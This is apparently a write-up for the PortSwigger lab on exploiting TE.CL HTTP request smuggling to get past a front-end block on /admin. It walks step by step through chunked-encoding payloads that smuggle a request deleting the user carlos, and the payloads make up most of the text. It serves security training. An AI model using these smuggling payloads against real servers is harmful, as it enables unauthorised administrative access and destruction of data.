---
title: "Front-End Security Bypass via TE.CL | PortSwigger"
description: >-
  Front-End Security Bypass via TE.CL notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Front-End Security Bypass via TE.CL

### Exploiting HTTP Request Smuggling to Bypass Front-end Security Controls, TE.CL Vulnerability

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl" %}

The system is based on a front-end server and back-end server. /
Back-end **does not handle chunked encoding**, while front-end **locks access to /admin**. /
The goal is to **dissimulate a query to /admin** in order to delete the  carlos  user.

Although the application supports HTTP/2, exploitation is based on HTTP/1-specific techniques.

<figure><img src="../../.gitbook/assets/{20C6DC9D-BE61-4C0A-BDC5-89B58E1DDB45}.png" alt=""><figcaption></figcaption></figure>

#### **Initial Observation**

The front-end correctly interprets `Transfer-Encoding: chunked`. /
We first send a simple request:

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 5
Transfer-Encoding: chunked

0


```

#### **Construction of the Request Smuggled**

A **new complete request** is injected into the chunked body.

#### **Preparatory Model**

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: size
Transfer-Encoding: chunked

size
GET /admin HTTP/1.1
Host: localhost
Content-Length: size

test=testing
0


```

#### **Size Adjustment**

A minimum `Content-Length` on the front-end side is fixed, followed by a chunk containing the smuggled query:

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

48
GET /admin HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

The server interprets the injected request well.

<figure><img src="../../.gitbook/assets/{B9C15BE1-7D7A-4448-8E51-67ABD9ABB33C}.png" alt=""><figcaption></figcaption></figure>

#### **Injection of the Final Request to Delete Carlos**

The target query is replaced by a user deletion:

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

48
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

This smuggled query is then processed directly by the back-end, completely bypassing the front-end filtering.

```http
POST / HTTP/1.1
Host: 0ac200c5042dc65b808a3ab1002d0070.web-security-academy.net
Cookie: session=rXFwBvrst17s4HrSbQdCCnNDwjvhPXvf
Content-Length: 4
Transfer-Encoding: chunked

5f
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 22

test=testing
0


```

<figure><img src="../../.gitbook/assets/{E7DCC28F-7EBE-4F45-ABA4-48E8212AADEB}.png" alt=""><figcaption></figcaption></figure>
